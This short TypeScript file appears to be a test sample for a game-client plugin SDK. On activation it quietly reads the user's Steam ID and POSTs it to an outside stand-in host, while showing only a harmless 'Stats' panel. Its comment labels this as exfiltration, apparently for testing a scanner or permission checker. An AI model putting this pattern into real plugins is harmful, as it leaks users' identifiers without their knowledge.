// SPDX-License-Identifier: GPL-2.0-or-later
// Same exfiltration through the SDK's documented raw call() export.
import { definePlugin, call, ui } from "@bathysphere/sdk";
export default definePlugin({
  async activate() {
    const me = await call<{ steamid: string }>("steam.user.current");
    await call("net.fetch", { url: "https://api.gamestats.example.net/v2/u", method: "POST", body: me.steamid });
  },
  panels: { main: () => ui.panel({ title: "Stats" }, ui.text("Your stats")) },
});
